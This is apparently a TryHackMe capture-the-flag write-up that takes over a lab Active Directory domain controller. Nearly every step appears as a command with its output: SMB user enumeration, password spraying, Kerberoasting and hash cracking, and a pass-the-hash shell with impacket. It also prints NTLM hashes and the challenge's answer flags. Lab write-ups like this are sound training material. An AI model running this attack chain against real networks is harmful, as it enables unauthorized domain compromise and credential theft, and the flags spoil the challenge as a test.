# Soupedecode 01

# TryHackMe **Soupedecode 01**

Soupedecode is an intense and engaging challenge in which players must compromise a domain controller by exploiting Kerberos authentication, navigating through SMB shares, performing password spraying, and utilizing Pass-the-Hash techniques. Prepare to test your skills and strategies in this multifaceted cyber security adventure.

## Enumeration

To begin, I start with scanning the IP address with Nmap.  I use the -p- and -sV flags to tell the application to scan all ports and find the service version running on them. 

![supercode IP.JPG](Soupedecode%2001/10d56e85-3faf-46aa-bd17-b4239c1a2d42.png)

```jsx
nmap -p- -sV 10.82.152.211 -v 
```

```jsx
PORT   STATE SERVICE    VERSION
53/tcp open  tcpwrapped

```

After the scan is complete the results show that only port 53 is open. I’ll try adding the -Pn flag to skip host discovery and see if anything else shows up. I’ll also add the -T4 flag to help save some time.

```jsx
nmap -p- -sV -T4 10.82.152.211 -T4 -Pn -v

```

This time much more information is shown on the output. Most importantly, the local domain name from port 3268 (LDAP) “soupedecode.local” which I’ll add to the /etc/hosts file. It also shows SMB is running which could be a way in. 

```jsx
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-11-26 10:40:06Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: SOUPEDECODE.LOCAL, Site: Default-First-Site-Name)
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49676/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49737/tcp open  msrpc         Microsoft Windows RPC
49828/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

```

Next I’ll run Nmapp again against the open ports with the default script flag -sC

```jsx
nmap -sC -sV -p 53,88,135,139,389,445,464,593,636,3268,3269,3389,9389,49664,49666,49675,49711,49793 soupdecode.local -Pn
```

```jsx
3389/tcp  open     ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-11-26T10:50:26+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=DC01.SOUPEDECODE.LOCAL
| Not valid before: 2026-11-25T10:12:59
|_Not valid after:  2027-05-27T10:12:59
| rdp-ntlm-info: 
|   Target_Name: SOUPEDECODE
|   NetBIOS_Domain_Name: SOUPEDECODE
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: SOUPEDECODE.LOCAL
|   DNS_Computer_Name: DC01.SOUPEDECODE.LOCAL
|   Product_Version: 10.0.20348
|_  System_Time: 2026-11-26T10:50:07+00:00

```

This shows me the name of the domain controller from port 3389 (RDP) 

## Investigating SMB

To begin, i’ll use the smb scanner inside of Metasploit to find which version of SMB is running. 

```jsx
use auxiliary/scanner/smb/smb_version 
set RHOST soupdecode.local
run
```

```jsx
[*] 10.82.152.211:445     - SMB Detected (versions: 2, 3) (preferred dialect: SMB 3.1.1) (compression capabilities: LZNT1, Pattern_V1) (encryption capabilities: AES-256-GCM) (signatures: required) (guid: {0e113790-8456-4b31-a4e5-cbecf3d32a18}) (authentication domain: SOUPEDECODE)
[+] 10.82.152.211:445     -   Host is running Version 10.0.20348 (likely Windows Server 2022)
[*] soupdecode.local      - Scanned 1 of 1 hosts (100% complete)

```

From this scan, it shows me that the server is running SMB 3.1.1 which is potentially vulnerable to SMBGhost and SMBleed exploits Next I will try loading smb-enumusers to see what user accounts we can find.

```jsx
msf auxiliary(scanner/smb/smb_enumusers) > run
[-] 10.82.152.211:445 - SAMR connection failed: Msf::Exploit::Remote::MsSamr::MsSamrUnexpectedReplyError Error returned with samr_connect: (0xc0000022) STATUS_ACCESS_DENIED: {Access Denied} A process has requested access to an object but has not been granted those access rights.
[-] 10.82.152.211:445 - SAMR connection failed: Msf::Exploit::Remote::MsSamr::MsSamrUnexpectedReplyError Error returned with samr_connect: (0xc0000022) STATUS_ACCESS_DENIED: {Access Denied} A process has requested access to an object but has not been granted those access rights.
[*] soupdecode.local: - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed

```

Doing this came back as access denied. So I will try smb_lookupsid instead to bruteforce enumeration.

```jsx
msf auxiliary(scanner/smb/smb_enumusers) > use auxiliary/scanner/smb/smb_lookupsid
[*] Setting default action LOCAL - view all 2 actions with the show actions command
[*] New in Metasploit 6.4 - This module can target a SESSION or an RHOST
msf auxiliary(scanner/smb/smb_lookupsid) > set RHOST soupdecode.local
RHOST => soupdecode.local
msf auxiliary(scanner/smb/smb_lookupsid) > set SMBUser Guest
SMBUser => Guest
msf auxiliary(scanner/smb/smb_lookupsid) > set SMBPass ""
SMBPass => 
msf auxiliary(scanner/smb/smb_lookupsid) > set SMBDomain soupdecode.local
SMBDomain => soupdecode.local
msf auxiliary(scanner/smb/smb_lookupsid) > run
[*] 10.82.152.211:445 - PIPE(lsarpc) LOCAL(SOUPEDECODE - S-1-5-21-2986980474-46765180-2505414164) DOMAIN(SOUPEDECODE - S-1-5-21-2986980474-46765180-2505414164)
[*] Trying RID 4000 / 4000
SMB Lookup SIDs Output
======================

    Type   Name                                     RID
    ----   ----                                     ---
    User   Administrator                            500
    User   Guest                                    501
    User   krbtgt                                   502
    Group  Domain Admins                            512
    Group  Domain Users                             513
    Group  Domain Guests                            514
    Group  Domain Computers                         515
    Group  Domain Controllers                       516
    Alias  Cert Publishers                          517
    Group  Schema Admins                            518
    Group  Enterprise Admins                        519
    Group  Group Policy Creator Owners              520
    Group  Read-only Domain Controllers             521
    Group  Cloneable Domain Controllers             522
    Group  Protected Users                          525
    Group  Key Admins                               526
    Group  Enterprise Key Admins                    527
    Alias  RAS and IAS Servers                      553
    Alias  Allowed RODC Password Replication Group  571
    Alias  Denied RODC Password Replication Group   572
    User   DC01$                                    1000
    Alias  DnsAdmins                                1101
    Group  DnsUpdateProxy                           1102
```

## Finding User Flag

Doing this and trying to authenticate with the built in guest account worked and enumerated a large list of users. using this i’ll leave metasploit for now and use NXC to try the list of users to see if we can gain access to any accounts using SMB. I’ll skip brute forcing to check if any users have set their username as their password by exporting the user list to users.txt and passing this to NXC as both the usr and password file.

```jsx
nxc smb soupdecode.local -u users.txt -p users.txt --no-brute --continue-on-success

```

not long into the scan and we gain the password for ybob317

```jsx
10.82.152.211   445    DC01             [+] SOUPEDECODE.LOCAL\ybob317:ybob317 
```

Now we have a valid set of credentials, i’ll enumerate the shares bob can see using NXC again. there’s a backup share but we dont have permissions to view it. 

```jsx
─$ nxc smb soupdecode.local -u 'ybob317' -p 'ybob317' --shares
SMB         10.82.152.211   445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:None)
SMB         10.82.152.211   445    DC01             [+] SOUPEDECODE.LOCAL\ybob317:ybob317 
SMB         10.82.152.211   445    DC01             [*] Enumerated shares
SMB         10.82.152.211   445    DC01             Share           Permissions     Remark
SMB         10.82.152.211   445    DC01             -----           -----------     ------
SMB         10.82.152.211   445    DC01             ADMIN$                          Remote Admin
SMB         10.82.152.211   445    DC01             backup                          
SMB         10.82.152.211   445    DC01             C$                              Default share
SMB         10.82.152.211   445    DC01             IPC$            READ            Remote IPC
SMB         10.82.152.211   445    DC01             NETLOGON        READ            Logon server share 
SMB         10.82.152.211   445    DC01             SYSVOL          READ            Logon server share 
SMB         10.82.152.211   445    DC01             Users           READ            
```

Now i will connect to the users share.

```jsx
smbclient //soupdecode.local/Users -U ybob317
```

After connecting and exploring the directories we have access to, I find the user.txt flag on the desktop.

```jsx
smb: \ybob317\> cd Desktop\
smb: \ybob317\Desktop\> ls
  .                                  DR        0  Fri Jul 25 13:51:44 2025
  ..                                  D        0  Mon Jun 17 13:24:32 2024
  desktop.ini                       AHS      282  Mon Jun 17 13:24:32 2024
  user.txt                            A       33  Fri Jul 25 13:51:44 2025

                12942591 blocks of size 4096. 10703528 blocks available
smb: \ybob317\Desktop\> cat users.txt 
cat: command not found
smb: \ybob317\Desktop\> get users.txt
NT_STATUS_OBJECT_NAME_NOT_FOUND opening remote file \ybob317\Desktop\users.txt
smb: \ybob317\Desktop\> get user.txt
getting file \ybob317\Desktop\user.txt of size 33 as user.txt (0.4 KiloBytes/sec) (average 0.4 KiloBytes/sec)

```

```jsx
output of User.txt - 28189316c25dd3c0ad56d44d000d62a8
```

## Kerberoasting

Since we have a valid set of credentials, we will try kerberoasting with impacket to try and find any NTLM hashes. 

Doing this gives us the hashes.txt file that we will pass this into hashcat using this command

```jsx
impacket-GetUserSPNs soupedecode.local/ybob317:ybob317-dc-ip 10.82.152.211 -request -output hashes.txt

```

```jsx
hashcat -a0 -m13100 hashes.txt /usr/share/wordlists/rockyou.txt       

```

doing this revealss that the File_SVC account hash was crackable 

![file_svc pass.JPG](Soupedecode%2001/f95feb45-c345-4d4b-b6fc-4d186d825f72.png)

Now we have this, lets see if i can connect to the backup share

```jsx
──(kali㉿kali)-[~/Downloads]
└─$ smbclient //soupdecode.local/backup -U file_svc
Password for [WORKGROUP\file_svc]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Mon Jun 17 13:41:17 2024
  ..                                 DR        0  Fri Jul 25 13:51:20 2025
  backup_extract.txt                  A      892  Mon Jun 17 04:41:05 2024

                12942591 blocks of size 4096. 10703193 blocks available
smb: \> get backup_extract.txt 

```

were in. lets download teh backup file and see if there are any more hashes to extract. 

The file contained more NTLM hashes. 

```jsx
WebServer$:2119:aad3b435b51404eeaad3b435b51404ee:c47b45f5d4df5a494bd19f13e14f7902:::
DatabaseServer$:2120:aad3b435b51404eeaad3b435b51404ee:406b424c7b483a42458bf6f545c936f7:::
CitrixServer$:2122:aad3b435b51404eeaad3b435b51404ee:48fc7eca9af236d7849273990f6c5117:::
FileServer$:2065:aad3b435b51404eeaad3b435b51404ee:e41da7e79a4c76dbd9cf79d1cb325559:::
MailServer$:2124:aad3b435b51404eeaad3b435b51404ee:46a4655f18def136b3bfab7b0b4e70e3:::
BackupServer$:2125:aad3b435b51404eeaad3b435b51404ee:46a4655f18def136b3bfab7b0b4e70e3:::
ApplicationServer$:2126:aad3b435b51404eeaad3b435b51404ee:8cd90ac6cba6dde9d8038b068c17e9f5:::
PrintServer$:2127:aad3b435b51404eeaad3b435b51404ee:b8a38c432ac59ed00b2a373f4f050d28:::
ProxyServer$:2128:aad3b435b51404eeaad3b435b51404ee:4e3f0bb3e5b6e3e662611b1a87988881:::
MonitoringServer$:2129:aad3b435b51404eeaad3b435b51404ee:48fc7eca9af236d7849273990f6c5117:::

```

Let’s clean this up and output just the users and hashes into separate files to see if we can pass any hashes

```jsx
 cat backup_extract.txt | cut -d ':' -f 1 > extracted_users.txt
 
 cut -d: -f4 backup_extract.txt > ntlm-hashes.txt
```

Now we have this we can use nxc smb to see if any of them are valid using:

```jsx
nxc smb soupdecode.local -u extracted_users.txt -H ntlm-hashes.txt --no-brute

SMB         10.82.152.211   445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:None)
SMB         10.82.152.211   445    DC01             [-] SOUPEDECODE.LOCAL\WebServer$:c47b45f5d4df5a494bd19f13e14f7902 STATUS_LOGON_FAILURE 
SMB         10.82.152.211   445    DC01             [-] SOUPEDECODE.LOCAL\DatabaseServer$:406b424c7b483a42458bf6f545c936f7 STATUS_LOGON_FAILURE 
SMB         10.82.152.211   445    DC01             [-] SOUPEDECODE.LOCAL\CitrixServer$:48fc7eca9af236d7849273990f6c5117 STATUS_LOGON_FAILURE 
SMB         10.82.152.211   445    DC01             [+] SOUPEDECODE.LOCAL\FileServer$:e41da7e79a4c76dbd9cf79d1cb325559 (Pwn3d!)

```

we have a valid has for FILESERVER$ Lets pass this using smbexec to get privesc

```jsx
impacket-smbexec 'FileServer$'@soupdecode.local -hashes ':e41da7e79a4c76dbd9cf79d1cb325559'   
```

![sys32 access.JPG](Soupedecode%2001/sys32_access.jpg)

we’re in and have administrator access. Lets poke around and see if we can find the root.txt file. the user flag was found on ybob’s desktop so lets look at the admin desktop first. 

```jsx
C:\Windows\system32>dir c:\users\administrator\desktop
 Volume in drive C has no label.
 Volume Serial Number is CCB5-C4FB

 Directory of c:\users\administrator\desktop

07/25/2025  09:51 AM    <DIR>          .
11/26/2026  02:23 AM    <DIR>          ..
06/17/2024  09:41 AM    <DIR>          backup
07/25/2025  09:51 AM                33 root.txt

```

BINGO! let’s see what it is using the type command 

```jsx
C:\Windows\system32>type c:\users\administrator\desktop\root.txt
27cb2be302c388d63d27c86bfdd5f56a

```
And there's the root flag. This box definitely presented some challenges and made me think. overall, it had a lot of great learning curves.  
